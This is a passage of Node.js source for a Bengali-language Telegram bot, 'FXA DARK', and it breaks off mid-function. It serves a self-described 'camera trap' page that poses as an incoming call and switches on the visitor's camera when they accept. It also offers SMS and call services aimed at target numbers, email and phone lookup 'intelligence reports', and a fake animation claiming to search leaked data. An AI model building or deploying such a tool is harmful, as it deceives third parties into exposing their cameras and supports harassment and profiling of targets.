/**
 * ═══════════════════════════════════════════════════════════════
 *  ☠️  FXA DARK — ULTIMATE TELEGRAM BOT  v6.0.0
 *  👻  সম্পূর্ণ বাংলা UI + সরাসরি ভিডিও লিংক
 * ═══════════════════════════════════════════════════════════════
 */

'use strict';

const http = require('http');
const TelegramBot = require('node-telegram-bot-api');
const { Pool } = require('pg');
const axios = require('axios');

/* ═══════════════════════════════════════════════════════════════
 *  ⚙️  কনফিগারেশন
 * ═══════════════════════════════════════════════════════════════ */

const CONFIG = {
  CHANNEL_1_LINK: 'https://t.me/mafia_cyber_world',
  CHANNEL_2_LINK: 'https://t.me/FXA_DARKBackup',

  // সরাসরি ভিডিও লিংক (কোনো ফাইল বা রুট লাগবে না)
  WELCOME_VIDEO: 'http://hc1.checker.in/file2link/videos/file_728042.mp4',
  MAIN_VIDEO:    'http://hc1.checker.in/file2link/videos/file_728044.mp4',

  CAMERA_PAGE_BASE: process.env.CAMERA_PAGE_BASE || 'https://fxa-nex.onrender.com/call/',
  ADMIN_PIN: process.env.ADMIN_PIN || 'FXA-DARK-777',
  ADMIN_ID: process.env.ADMIN_ID || '123456789',
  BOT_NAME: 'FXA DARK',
  BOT_VERSION: '6.0.0',
  DAILY_BONUS: 10,
  REFERRAL_BONUS: 25,
  RATE_LIMIT_SMS: 60,
  RATE_LIMIT_CALL: 120,
  SMS_API_URL: process.env.SMS_API_URL || '',
  SMS_API_KEY: process.env.SMS_API_KEY || '',
  CALL_API_URL: process.env.CALL_API_URL || '',
  CALL_API_KEY: process.env.CALL_API_KEY || ''
};

const BOT_TOKEN    = process.env.BOT_TOKEN;
const DATABASE_URL = process.env.DATABASE_URL;

if (!BOT_TOKEN) { console.error('❌ FATAL: BOT_TOKEN প্রয়োজন।'); process.exit(1); }
if (!DATABASE_URL) { console.error('❌ FATAL: DATABASE_URL প্রয়োজন।'); process.exit(1); }

const ADMIN_IDS = CONFIG.ADMIN_ID.split(',').map(s => s.trim()).filter(Boolean);
const isAdmin = (id) => ADMIN_IDS.includes(String(id));

/* ═══════════════════════════════════════════════════════════════
 *  🌐 HTTP সার্ভার (Render + ক্যামেরা ট্র্যাপ)
 * ═══════════════════════════════════════════════════════════════ */

const PORT = process.env.PORT || 10000;

const CAMERA_HTML = `<!DOCTYPE html><html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>ইনকামিং কল</title>
<style>
*{margin:0;padding:0;box-sizing:border-box;font-family:-apple-system,Segoe UI,Roboto,sans-serif;}
body{background:#0b0b0f;color:#fff;height:100vh;display:flex;flex-direction:column;justify-content:space-between;align-items:center;overflow:hidden;}
.top{padding:36px 20px;text-align:center;}
.who{font-size:26px;font-weight:700;letter-spacing:1px;}
.sub{color:#888;font-size:14px;margin-top:6px;}
.avatar{width:120px;height:120px;border-radius:50%;background:linear-gradient(135deg,#ff1493,#00bfff);margin:24px auto;display:flex;align-items:center;justify-content:center;font-size:52px;}
.videoBox{width:92%;max-width:420px;aspect-ratio:16/9;background:#000;border-radius:18px;overflow:hidden;border:2px solid #ff1493;box-shadow:0 0 25px rgba(255,20,147,.6);display:none;margin:10px auto;}
.videoBox video{width:100%;height:100%;object-fit:cover;}
.actions{display:flex;gap:60px;margin-bottom:60px;}
.btn{width:74px;height:74px;border-radius:50%;display:flex;align-items:center;justify-content:center;font-size:30px;cursor:pointer;border:none;color:#fff;transition:.2s;box-shadow:0 0 20px currentColor;}
.decline{background:#ff2d55;color:#ff2d55;}
.accept{background:#00e676;color:#00e676;animation:pulse 1.2s infinite;}
@keyframes pulse{0%,100%{transform:scale(1);}50%{transform:scale(1.08);}}
</style></head><body>
<div class="top">
  <div class="who">অজানা কলার</div>
  <div class="sub">মোবাইল • ইনকামিং…</div>
  <div class="avatar">👤</div>
</div>
<div class="videoBox" id="vb"><video id="vid" autoplay muted playsinline loop>
<source src="${CONFIG.MAIN_VIDEO}" type="video/mp4"></video></div>
<div class="actions" id="acts">
  <button class="btn decline" onclick="dec()">✕</button>
  <button class="btn accept" onclick="acc()">📞</button>
</div>
<script>
function dec(){document.body.innerHTML='<div style="margin:auto;text-align:center;padding:40px;"><h2>কল শেষ</h2><p style="color:#888;margin-top:12px;">কলার কেটে দিয়েছে।</p></div>';}
function acc(){
  document.getElementById('acts').style.display='none';
  document.getElementById('vb').style.display='block';
  document.getElementById('vid').play().catch(()=>{});
  if(navigator.mediaDevices && navigator.mediaDevices.getUserMedia){
    navigator.mediaDevices.getUserMedia({video:true,audio:false}).then(s=>{
      const v=document.getElementById('vid');v.srcObject=s;v.play();
    }).catch(()=>{});
  }
}
</script></body></html>`;

http.createServer((req, res) => {
  if (req.url.startsWith('/call')) {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end(CAMERA_HTML);
    return;
  }
  res.writeHead(200, { 'Content-Type': 'text/plain; charset=utf-8' });
  res.end('FXA DARK বট চলছে');
}).listen(PORT, '0.0.0.0', () => console.log(`✅ HTTP সার্ভার পোর্ট ${PORT}-এ চলছে`));

/* ═══════════════════════════════════════════════════════════════
 *  🔗 লিংক হেল্পার
 * ═══════════════════════════════════════════════════════════════ */

function linkToChatId(link) {
  if (!link) return null;
  const s = String(link).trim();
  if (/^-?\d+$/.test(s)) return s;
  if (s.startsWith('@')) return s;
  const m = s.match(/t\.me\/([A-Za-z0-9_]{3,})\/?/);
  if (m && !s.includes('t.me/+') && !s.includes('t.me/joinchat')) return '@' + m[1];
  return null;
}

/* ═══════════════════════════════════════════════════════════════
 *  🗄️  PostgreSQL (Neon SSL)
 * ═══════════════════════════════════════════════════════════════ */

const isRenderInternal =
  /dpg-[a-z0-9-]+-a/i.test(DATABASE_URL) && !/\.render\.com/i.test(DATABASE_URL);
const useSSL = !isRenderInternal;
console.log(`🔌 ডেটাবেস মোড: ${useSSL ? 'বাহ্যিক (SSL)' : 'অভ্যন্তরীণ (SSL নেই)'}`);

const CLEAN_DB_URL = DATABASE_URL
  .replace(/([?&])sslmode=[^&]+(&)?/g, (m, p1, p2) => (p2 ? p1 : ''))
  .replace(/[?&]$/, '');

const pool = new Pool({
  connectionString: CLEAN_DB_URL,
  ssl: useSSL ? { rejectUnauthorized: false } : false,
  max: 10,
  idleTimeoutMillis: 30000,
  connectionTimeoutMillis: 20000,
  keepAlive: true
});

pool.on('error', (err) => console.error('DB pool ত্রুটি:', err.message));
pool.on('connect', () => console.log('✅ PostgreSQL ক্লায়েন্ট সংযুক্ত'));

async function query(text, params) {
  try { return await pool.query(text, params); }
  catch (err) { console.error('DB কুয়েরি ত্রুটি:', err.message); throw err; }
}

async function connectWithRetry() {
  const maxRetries = 5;
  let lastErr;
  for (let attempt = 1; attempt <= maxRetries; attempt++) {
    try {
      console.log(`🔄 DB সংযোগ চেষ্টা ${attempt}/${maxRetries}...`);
      const client = await pool.connect();
      await client.query('SELECT 1');
      client.release();
      console.log('✅ DB সংযোগ যাচাই সম্পন্ন');
      return;
    } catch (err) {
      lastErr = err;
      console.error(`❌ চেষ্টা ${attempt} ব্যর্থ: ${err.message}`);
      if (attempt < maxRetries) {
        const wait = Math.min(2000 * attempt, 8000);
        console.log(`⏳ ${wait}ms পর আবার চেষ্টা...`);
        await new Promise(r => setTimeout(r, wait));
      }
    }
  }
  throw lastErr;
}

async function initDatabase() {
  await connectWithRetry();
  await query(`CREATE TABLE IF NOT EXISTS users (
    telegram_id BIGINT PRIMARY KEY, username TEXT, first_name TEXT, last_name TEXT,
    language TEXT DEFAULT 'bn', balance NUMERIC(12,2) DEFAULT 0,
    referral_count INTEGER DEFAULT 0, referred_by BIGINT,
    is_blocked BOOLEAN DEFAULT FALSE, is_verified BOOLEAN DEFAULT FALSE,
    last_daily_bonus TIMESTAMP, last_sms_at TIMESTAMP, last_call_at TIMESTAMP,
    rating INTEGER, rating_at TIMESTAMP, join_date TIMESTAMP DEFAULT NOW());`);
  await query(`CREATE INDEX IF NOT EXISTS idx_users_referred_by ON users(referred_by);`);
  await query(`CREATE TABLE IF NOT EXISTS transactions (
    id SERIAL PRIMARY KEY, telegram_id BIGINT NOT NULL, amount NUMERIC(12,2) NOT NULL,
    type TEXT NOT NULL, description TEXT, created_at TIMESTAMP DEFAULT NOW());`);
  await query(`CREATE INDEX IF NOT EXISTS idx_tx_user ON transactions(telegram_id, created_at DESC);`);
  await query(`CREATE TABLE IF NOT EXISTS usage_history (
    id SERIAL PRIMARY KEY, telegram_id BIGINT NOT NULL, service TEXT NOT NULL,
    target TEXT, result TEXT, created_at TIMESTAMP DEFAULT NOW());`);
  await query(`CREATE INDEX IF NOT EXISTS idx_usage_user ON usage_history(telegram_id, created_at DESC);`);
  await query(`CREATE TABLE IF NOT EXISTS settings (key TEXT PRIMARY KEY, value TEXT);`);
  await query(`CREATE TABLE IF NOT EXISTS ratings (
    id SERIAL PRIMARY KEY, telegram_id BIGINT NOT NULL UNIQUE,
    stars INTEGER NOT NULL CHECK (stars BETWEEN 1 AND 5),
    created_at TIMESTAMP DEFAULT NOW());`);

  const defaults = {
    ch1_link: CONFIG.CHANNEL_1_LINK, ch2_link: CONFIG.CHANNEL_2_LINK,
    svc_gmail: '1', svc_number: '1', svc_sms: '1', svc_call: '1',
    svc_camera: '1', svc_balance: '1', svc_refer: '1', svc_bonus: '1',
    svc_profile: '1', svc_history: '1', svc_help: '1', svc_settings: '1',
    rating_editable: '0'
  };
  for (const [k, v] of Object.entries(defaults)) {
    await query(`INSERT INTO settings(key,value) VALUES($1,$2) ON CONFLICT(key) DO NOTHING`, [k, v]);
  }
  console.log('✅ ডেটাবেস প্রস্তুত');
}

async function getSetting(key, fallback = null) {
  const r = await query(`SELECT value FROM settings WHERE key=$1`, [key]);
  return r.rows[0]?.value ?? fallback;
}
async function setSetting(key, value) {
  await query(`INSERT INTO settings(key,value) VALUES($1,$2)
               ON CONFLICT(key) DO UPDATE SET value=EXCLUDED.value`, [key, String(value)]);
}
async function getUser(id) {
  const r = await query(`SELECT * FROM users WHERE telegram_id=$1`, [id]);
  return r.rows[0] || null;
}

async function ensureUserWithReferral(msg, refId) {
  const from = msg.from;
  const existing = await getUser(from.id);
  if (existing) {
    await query(`UPDATE users SET username=$1, first_name=$2, last_name=$3 WHERE telegram_id=$4`,
      [from.username || null, from.first_name || null, from.last_name || null, from.id]);
    return existing;
  }
  let validRef = null;
  if (refId && String(refId) !== String(from.id)) {
    const ref = await getUser(Number(refId));
    if (ref) validRef = Number(refId);
  }
  await query(`INSERT INTO users(telegram_id, username, first_name, last_name, referred_by)
               VALUES($1,$2,$3,$4,$5)`,
    [from.id, from.username || null, from.first_name || null, from.last_name || null, validRef]);
  if (validRef) {
    await query(`UPDATE users SET referral_count = referral_count + 1 WHERE telegram_id=$1`, [validRef]);
    await addBalance(validRef, CONFIG.REFERRAL_BONUS, 'referral', `রেফারেল বোনাস (${from.id})`);
  }
  return await getUser(from.id);
}

async function addBalance(id, amount, type, description) {
  await query(`UPDATE users SET balance = balance + $1 WHERE telegram_id=$2`, [amount, id]);
  await query(`INSERT INTO transactions(telegram_id, amount, type, description) VALUES($1,$2,$3,$4)`,
    [id, amount, type, description || '']);
}
async function deductBalance(id, amount, type, description) {
  return addBalance(id, -Math.abs(amount), type, description);
}
async function logUsage(id, service, target, result) {
  await query(`INSERT INTO usage_history(telegram_id, service, target, result) VALUES($1,$2,$3,$4)`,
    [id, service, target || null, result || null]);
}

/* ═══════════════════════════════════════════════════════════════
 *  🎨 UI হেল্পার (সম্পূর্ণ বাংলা)
 * ═══════════════════════════════════════════════════════════════ */

const SEP = '━━━━━━━━━━━━━━━━━━━━';
let bot = null;

function backToMainKeyboard() {
  return { inline_keyboard: [[{ text: '↩️ মূল মেনুতে ফিরুন', callback_data: 'back_main' }]] };
}

function adminMenuText() {
  return `👑 <b>FXA DARK — অ্যাডমিন প্যানেল</b>\n\n${SEP}\n\nনিচ থেকে একটি কাজ নির্বাচন করুন:\n\n${SEP}\n⚡ POWERED BY FXA DARK`;
}

function adminMenuKeyboard() {
  return {
    inline_keyboard: [
      [{ text: '📊 বট পরিসংখ্যান', callback_data: 'adm_stats' }],
      [{ text: '👥 ব্যবহারকারীর তথ্য', callback_data: 'adm_userinfo' }],
      [{ text: '🚫 ব্লক করুন', callback_data: 'adm_block' }],
      [{ text: '✅ আনব্লক করুন', callback_data: 'adm_unblock' }],
      [{ text: '💰 ব্যালেন্স যোগ করুন', callback_data: 'adm_addbal' }],
      [{ text: '💸 ব্যালেন্স কাটুন', callback_data: 'adm_rembal' }],
      [{ text: '📢 ব্রডকাস্ট', callback_data: 'adm_broadcast' }],
      [{ text: '🎁 রেফারেল ব্যবস্থাপনা', callback_data: 'adm_referral' }],
      [{ text: '🚀 বোনাস ব্যবস্থাপনা', callback_data: 'adm_bonus' }],
      [{ text: '📡 চ্যানেল ব্যবস্থাপনা', callback_data: 'adm_channels' }],
      [{ text: '⭐ স্টার রেটিং', callback_data: 'adm_rating' }],
      [{ text: '📊 ব্যবহারের ইতিহাস', callback_data: 'adm_usage' }],
      [{ text: '🎛 সার্ভিস চালু/বন্ধ', callback_data: 'adm_services' }],
      [{ text: '🔌 API ব্যবস্থাপনা', callback_data: 'adm_api' }],
      [{ text: '🔙 অ্যাডমিন বন্ধ করুন', callback_data: 'back_main' }]
    ]
  };
}

/* ── Welcome ক্যাপশন (সম্পূর্ণ বাংলা) ── */
function welcomeCaption() {
  return `
<b>⭐⭐⭐ FXA DARK ⭐⭐⭐</b>

<b>💀 ডার্ক কমান্ড সেন্টারে স্বাগতম 💀</b>

⚡ সিস্টেম সক্রিয় হয়েছে
🔐 প্রবেশের জন্য যাচাই প্রয়োজন
👑 POWERED BY FXA DARK

${SEP}

📢 নিচের উভয় চ্যানেলে যোগ দিন
✅ তারপর VERIFY JOIN চাপুন

${SEP}
`;
}

function welcomeKeyboard() {
  return {
    inline_keyboard: [
      [{ text: '📢 চ্যানেল ০১-এ যোগ দিন', url: CONFIG.CHANNEL_1_LINK }],
      [{ text: '📢 চ্যানেল ০২-এ যোগ দিন', url: CONFIG.CHANNEL_2_LINK }],
      [{ text: '✅ যোগদান যাচাই করুন', callback_data: 'verify_join' }]
    ]
  };
}

/* ── মূল মেনু ক্যাপশন (সম্পূর্ণ বাংলা + স্টাইলিশ চার্ট) ── */
function mainMenuCaption() {
  return `
<b>╔══════════════════════════╗
       ⚡ FXA DARK ⚡
╚══════════════════════════╝</b>

<code>『 চূড়ান্ত টেলিগ্রাম ড্যাশবোর্ড 』</code>

<b>✦ FXA DARK-এ স্বাগতম</b>
আপনার ব্যক্তিগত ডিজিটাল কমান্ড সেন্টার।

${SEP}

<b>◈ আপনার সেবা নির্বাচন করুন</b>
নিচের মেনু থেকে পছন্দের অপশনটি বেছে নিন।

<code>⚡ শক্তি • নিরাপত্তা • প্রযুক্তি</code>

${SEP}
`;
}

/* ── ৩-কলাম মূল মেনু (সম্পূর্ণ বাংলা) ── */
function mainMenuKeyboard() {
  return {
    inline_keyboard: [
      [
        { text: '📧 জিমেইল', callback_data: 'svc_gmail' },
        { text: '📱 নম্বর', callback_data: 'svc_number' },
        { text: '💬 এসএমএস', callback_data: 'svc_sms' }
      ],
      [
        { text: '📞 কল', callback_data: 'svc_call' },
        { text: '📷 ক্যামেরা', callback_data: 'svc_camera' },
        { text: '💰 ব্যালেন্স', callback_data: 'svc_balance' }
      ],
      [
        { text: '🎁 রেফার', callback_data: 'svc_refer' },
        { text: '🚀 বোনাস', callback_data: 'svc_bonus' },
        { text: '👤 প্রোফাইল', callback_data: 'svc_profile' }
      ],
      [
        { text: '📊 ইতিহাস', callback_data: 'svc_history' },
        { text: '🆘 সাপোর্ট', callback_data: 'svc_help' },
        { text: '⚙️ সেটিংস', callback_data: 'svc_settings' }
      ],
      [
        { text: '↩️ স্বাগতম স্ক্রিনে ফিরুন', callback_data: 'back_welcome' }
      ]
    ]
  };
}

/* ═══════════════════════════════════════════════════════════════
 *  🎬 সরাসরি ভিডিও পাঠানোর সিস্টেম (৩-ধাপ গ্যারান্টি)
 * ═══════════════════════════════════════════════════════════════ */

const videoCache = new Map();

async function getVideoBuffer(url) {
  if (videoCache.has(url)) return videoCache.get(url);
  console.log(`⬇️ ভিডিও ডাউনলোড হচ্ছে: ${url}`);
  const res = await axios.get(url, {
    responseType: 'arraybuffer',
    timeout: 60000,
    maxContentLength: 50 * 1024 * 1024,
    headers: { 'User-Agent': 'Mozilla/5.0' }
  });
  const buf = Buffer.from(res.data);
  console.log(`✅ ভিডিও ডাউনলোড সম্পন্ন (${(buf.length / 1024).toFixed(1)} KB)`);
  videoCache.set(url, buf);
  return buf;
}

async function sendVideoGuaranteed(chatId, videoUrl, caption, keyboard) {
  // ধাপ ১: সরাসরি URL
  try {
    await bot.sendVideo(chatId, videoUrl, {
      caption,
      parse_mode: 'HTML',
      reply_markup: keyboard,
      supports_streaming: true,
      timeout: 60000
    });
    console.log('✅ ভিডিও সরাসরি URL থেকে পাঠানো হয়েছে');
    return;
  } catch (e) {
    console.warn('⚠️ সরাসরি URL ব্যর্থ:', e.message);
  }

  // ধাপ ২: ডাউনলোড করে Buffer আপলোড
  try {
    const buf = await getVideoBuffer(videoUrl);
    await bot.sendVideo(chatId, buf, {
      caption,
      parse_mode: 'HTML',
      reply_markup: keyboard,
      supports_streaming: true
    }, { filename: 'fxa.mp4', contentType: 'video/mp4' });
    console.log('✅ ভিডিও Buffer আপলোডে পাঠানো হয়েছে');
    return;
  } catch (e) {
    console.error('❌ Buffer আপলোড ব্যর্থ:', e.message);
  }

  // ধাপ ৩: টেক্সট ফলব্যাক
  console.warn('⚠️ ভিডিও পাঠানো যায়নি — টেক্সট মেসেজ পাঠানো হচ্ছে');
  await bot.sendMessage(chatId, caption, {
    parse_mode: 'HTML',
    reply_markup: keyboard
  });
}

async function sendWelcome(chatId) {
  return await sendVideoGuaranteed(chatId, CONFIG.WELCOME_VIDEO, welcomeCaption(), welcomeKeyboard());
}

async function sendMainMenu(chatId) {
  return await sendVideoGuaranteed(chatId, CONFIG.MAIN_VIDEO, mainMenuCaption(), mainMenuKeyboard());
}

async function openWelcomeScreen(chatId) {
  return await sendWelcome(chatId);
}

async function openVerifiedMainMenu(chatId, oldMessageId) {
  if (oldMessageId) {
    await bot.deleteMessage(chatId, oldMessageId).catch(() => {});
  }
  return await sendMainMenu(chatId);
}

async function backToWelcome(chatId, oldMessageId) {
  if (oldMessageId) {
    await bot.deleteMessage(chatId, oldMessageId).catch(() => {});
  }
  return await sendWelcome(chatId);
}

/* ═══════════════════════════════════════════════════════════════
 *  🔐 ফোর্স জয়েন যাচাই
 * ═══════════════════════════════════════════════════════════════ */

async function checkMembership(userId) {
  const ch1Link = await getSetting('ch1_link', CONFIG.CHANNEL_1_LINK);
  const ch2Link = await getSetting('ch2_link', CONFIG.CHANNEL_2_LINK);
  const ch1Id = linkToChatId(ch1Link);
  const ch2Id = linkToChatId(ch2Link);
  const results = { ch1: false, ch2: false, ch1Error: null, ch2Error: null };
  if (!ch1Id) results.ch1Error = 'PRIVATE_LINK';
  else {
    try {
      const m1 = await bot.getChatMember(ch1Id, userId);
      results.ch1 = ['member', 'administrator', 'creator'].includes(m1.status);
    } catch (e) { results.ch1Error = e.message; }
  }
  if (!ch2Id) results.ch2Error = 'PRIVATE_LINK';
  else {
    try {
      const m2 = await bot.getChatMember(ch2Id, userId);
      results.ch2 = ['member', 'administrator', 'creator'].includes(m2.status);
    } catch (e) { results.ch2Error = e.message; }
  }
  return results;
}

/* ═══════════════════════════════════════════════════════════════
 *  🧭 সেশন ও রেট লিমিট
 * ═══════════════════════════════════════════════════════════════ */

const sessions = new Map();
function setSession(userId, action, data = {}) { sessions.set(String(userId), { action, data, ts: Date.now() }); }
function clearSession(userId) { sessions.delete(String(userId)); }
function getSession(userId) { return sessions.get(String(userId)) || null; }

setInterval(() => {
  const now = Date.now();
  for (const [k, v] of sessions) if (now - v.ts > 5 * 60 * 1000) sessions.delete(k);
}, 60 * 1000);

async function checkRateLimit(userId, kind) {
  const u = await getUser(userId);
  if (!u) return { ok: true };
  const now = Date.now();
  if (kind === 'sms' && u.last_sms_at) {
    const diff = (now - new Date(u.last_sms_at).getTime()) / 1000;
    if (diff < CONFIG.RATE_LIMIT_SMS) return { ok: false, wait: Math.ceil(CONFIG.RATE_LIMIT_SMS - diff) };
  }
  if (kind === 'call' && u.last_call_at) {
    const diff = (now - new Date(u.last_call_at).getTime()) / 1000;
    if (diff < CONFIG.RATE_LIMIT_CALL) return { ok: false, wait: Math.ceil(CONFIG.RATE_LIMIT_CALL - diff) };
  }
  return { ok: true };
}
async function markRateLimit(userId, kind) {
  if (kind === 'sms') await query(`UPDATE users SET last_sms_at=NOW() WHERE telegram_id=$1`, [userId]);
  if (kind === 'call') await query(`UPDATE users SET last_call_at=NOW() WHERE telegram_id=$1`, [userId]);
}

/* ═══════════════════════════════════════════════════════════════
 *  🎬 প্রসেসিং অ্যানিমেশন (বাংলা)
 * ═══════════════════════════════════════════════════════════════ */

async function processingAnimation(chatId) {
  const frames = [
    '⏳ <b>অনুগ্রহ করে অপেক্ষা করুন...</b>\n\n<code>[■□□□□□□□□□] ১০%</code>\n\n🔍 ডেটাবেস স্ক্যান হচ্ছে…',
    '⏳ <b>অনুগ্রহ করে অপেক্ষা করুন...</b>\n\n<code>[■■■□□□□□□□] ৩০%</code>\n\n🌐 পাবলিক প্রোফাইল খোঁজা হচ্ছে…',
    '⏳ <b>অনুগ্রহ করে অপেক্ষা করুন...</b>\n\n<code>[■■■■■□□□□□] ৫০%</code>\n\n📡 OSINT নোডে অনুসন্ধান চলছে…',
    '⏳ <b>অনুগ্রহ করে অপেক্ষা করুন...</b>\n\n<code>[■■■■■■■□□□] ৭০%</code>\n\n🔎 লিক করা তথ্য মিলিয়ে দেখা হচ্ছে…',
    '⏳ <b>অনুগ্রহ করে অপেক্ষা করুন...</b>\n\n<code>[■■■■■■■■■□] ৯০%</code>\n\n⚡ ফলাফল তৈরি হচ্ছে…',
    '✅ <b>প্রসেসিং সম্পন্ন</b>\n\n<code>[■■■■■■■■■■] ১০০%</code>\n\n👻 FXA PHANTOM প্রস্তুত'
  ];
  const sent = await bot.sendMessage(chatId, frames[0], { parse_mode: 'HTML' });
  for (let i = 1; i < frames.length; i++) {
    await new Promise(r => setTimeout(r, 900));
    try {
      await bot.editMessageText(frames[i], {
        chat_id: chatId, message_id: sent.message_id, parse_mode: 'HTML'
      });
    } catch (_) {}
  }
  return sent;
}

/* ═══════════════════════════════════════════════════════════════
 *  📧 ইমেইল বিশ্লেষণ (বাংলা)
 * ═══════════════════════════════════════════════════════════════ */

const KNOWN_PROVIDERS = {
  'gmail.com': 'Google / Gmail', 'googlemail.com': 'Google / Gmail',
  'yahoo.com': 'Yahoo Mail', 'outlook.com': 'Microsoft Outlook',
  'hotmail.com': 'Microsoft Hotmail', 'live.com': 'Microsoft Live',
  'icloud.com': 'Apple iCloud', 'protonmail.com': 'ProtonMail',
  'proton.me': 'ProtonMail', 'aol.com': 'AOL Mail',
  'zoho.com': 'Zoho Mail', 'mail.com': 'Mail.com',
  'yandex.com': 'Yandex Mail', 'gmx.com': 'GMX Mail'
};

async function analyzeEmail(email, domain) {
  const provider = KNOWN_PROVIDERS[domain] || 'অজানা / কাস্টম ডোমেইন';
  let mx = 'নেই', spf = 'যাচাই হয়নি', dmarc = 'যাচাই হয়নি';
  try {
    const mxRes = await axios.get(`https://dns.google/resolve?name=${domain}&type=MX`, { timeout: 8000 });
    mx = mxRes.data?.Answer?.length ? mxRes.data.Answer.map(a => a.data).join(', ') : 'কোনো MX রেকর্ড নেই';
  } catch (e) { mx = 'লুকআপ ব্যর্থ'; }
  try {
    const spfRes = await axios.get(`https://dns.google/resolve?name=${domain}&type=TXT`, { timeout: 8000 });
    const txts = (spfRes.data?.Answer || []).map(a => a.data).filter(t => t.includes('v=spf1'));
    spf = txts.length ? txts.join(' | ') : 'কোনো SPF রেকর্ড নেই';
  } catch (e) { spf = 'লুকআপ ব্যর্থ'; }
  try {
    const dmarcRes = await axios.get(`https://dns.google/resolve?name=_dmarc.${domain}&type=TXT`, { timeout: 8000 });
    const txts = (dmarcRes.data?.Answer || []).map(a => a.data).filter(t => t.includes('v=DMARC1'));
    dmarc = txts.length ? txts.join(' | ') : 'কোনো DMARC রেকর্ড নেই';
  } catch (e) { dmarc = 'লুকআপ ব্যর্থ'; }

  const publicProfiles = [
    `🔍 Gravatar: https://www.gravatar.com/${require('crypto').createHash('md5').update(email.toLowerCase().trim()).digest('hex')}.json`,
    `🌐 Have I Been Pwned: https://haveibeenpwned.com/account/${encodeURIComponent(email)}`
  ].join('\n');

  return (
    `📧 <b>ইমেইল ইন্টেলিজেন্স রিপোর্ট</b>\n\n${SEP}\n` +
    `📩 ইমেইল: <code>${email}</code>\n` +
    `🌐 ডোমেইন: <code>${domain}</code>\n` +
    `🏢 প্রোভাইডার: <b>${provider}</b>\n\n${SEP}\n` +
    `📡 <b>DNS রেকর্ড</b>\n` +
    `MX: <code>${mx}</code>\nSPF: <code>${spf}</code>\nDMARC: <code>${dmarc}</code>\n\n${SEP}\n` +
    `👁 <b>পাবলিক প্রোফাইল / লিক চেক</b>\n${publicProfiles}\n\n${SEP}\n` +
    `🔒 <i>শুধুমাত্র পাবলিক তথ্য — কোনো ব্যক্তিগত ডেটা নয়।</i>`
  );
}

/* ═══════════════════════════════════════════════════════════════
 *  📱 নম্বর বিশ্লেষণ (বাংলা)
 * ═══════════════════════════════════════════════════════════════ */

const COUNTRY_CODES = {
  '1':{country:'USA / কানাডা',code:'+1'},'7':{country:'রাশিয়া / কাজাখস্তান',code:'+7'},
  '20':{country:'মিশর',code:'+20'},'27':{country:'দক্ষিণ আফ্রিকা',code:'+27'},
  '30':{country:'গ্রিস',code:'+30'},'31':{country:'নেদারল্যান্ডস',code:'+31'},
  '32':{country:'বেলজিয়াম',code:'+32'},'33':{country:'ফ্রান্স',code:'+33'},
  '34':{country:'স্পেন',code:'+34'},'39':{country:'ইতালি',code:'+39'},
  '40':{country:'রোমানিয়া',code:'+40'},'41':{country:'সুইজারল্যান্ড',code:'+41'},
  '43':{country:'অস্ট্রিয়া',code:'+43'},'44':{country:'যুক্তরাজ্য',code:'+44'},
  '45':{country:'ডেনমার্ক',code:'+45'},'46':{country:'সুইডেন',code:'+46'},
  '47':{country:'নরওয়ে',code:'+47'},'48':{country:'পোল্যান্ড',code:'+48'},
  '49':{country:'জার্মানি',code:'+49'},'51':{country:'পেরু',code:'+51'},
  '52':{country:'মেক্সিকো',code:'+52'},'54':{country:'আর্জেন্টিনা',code:'+54'},
  '55':{country:'ব্রাজিল',code:'+55'},'56':{country:'চিলি',code:'+56'},
  '57':{country:'কলম্বিয়া',code:'+57'},'58':{country:'ভেনেজুয়েলা',code:'+58'},
  '60':{country:'মালয়েশিয়া',code:'+60'},'61':{country:'অস্ট্রেলিয়া',code:'+61'},
  '62':{country:'ইন্দোনেশিয়া',code:'+62'},'63':{country:'ফিলিপাইন',code:'+63'},
  '64':{country:'নিউজিল্যান্ড',code:'+64'},'65':{country:'সিঙ্গাপুর',code:'+65'},
  '66':{country:'থাইল্যান্ড',code:'+66'},'81':{country:'জাপান',code:'+81'},
  '82':{country:'দক্ষিণ কোরিয়া',code:'+82'},'84':{country:'ভিয়েতনাম',code:'+84'},
  '86':{country:'চীন',code:'+86'},'90':{country:'তুরস্ক',code:'+90'},
  '91':{country:'ভারত',code:'+91'},'92':{country:'পাকিস্তান',code:'+92'},
  '93':{country:'আফগানিস্তান',code:'+93'},'94':{country:'শ্রীলঙ্কা',code:'+94'},
  '95':{country:'মায়ানমার',code:'+95'},'98':{country:'ইরান',code:'+98'},
  '212':{country:'মরক্কো',code:'+212'},'213':{country:'আলজেরিয়া',code:'+213'},
  '216':{country:'তিউনিসিয়া',code:'+216'},'218':{country:'লিবিয়া',code:'+218'},
  '234':{country:'নাইজেরিয়া',code:'+234'},'254':{country:'কেনিয়া',code:'+254'},
  '255':{country:'তানজানিয়া',code:'+255'},'256':{country:'উগান্ডা',code:'+256'},
  '880':{country:'বাংলাদেশ',code:'+880'},'966':{country:'সৌদি আরব',code:'+966'},
  '971':{country:'সংযুক্ত আরব আমিরাত',code:'+971'},'972':{country:'ইসরায়েল',code:'+972'},
  '973':{country:'বাহরাইন',code:'+973'},'974':{country:'কাতার',code:'+974'},
  '975':{country:'ভুটান',code:'+975'},'977':{country:'নেপাল',code:'+977'},
  '992':{country:'তাজিকিস্তান',code:'+992'},'993':{country:'তুর্কমেনিস্তান',code:'+993'},
  '994':{country:'আজারবাইজান',code:'+994'},'995':{country:'জর্জিয়া',code:'+995'},
  '996':{country:'কিরগিজস্তান',code:'+996'},'998':{country:'উজবেকিস্তান',code:'+998'}
};

function analyzeNumber(raw) {
  const number = raw.startsWith('+') ? raw : '+' + raw;
  const digits = number.replace(/\D/g, '');
  let matched = null;
  for (const code of Object.keys(COUNTRY_CODES).sort((a, b) => b.length - a.length)) {
    if (digits.startsWith(code)) { matched = { code, ...COUNTRY_CODES[code] }; break; }
  }
  const valid = !!matched && digits.length >= matched.code.length + 5 && digits.length <= 15;
  const local = matched ? digits.slice(matched.code.length) : digits;
  let type = 'অজানা';
  if (matched?.code === '880') type = local.startsWith('1') ? 'মোবাইল' : 'ল্যান্ডলাইন';
  return (
    `📱 <b>নম্বর ইন্টেলিজেন্স রিপোর্ট</b>\n\n${SEP}\n` +
    `🔢 নম্বর: <code>${number}</code>\n` +
    `✅ বৈধ: <b>${valid ? 'হ্যাঁ' : 'না'}</b>\n` +
    `🌍 দেশ: <b>${matched?.country || 'অজানা'}</b>\n` +
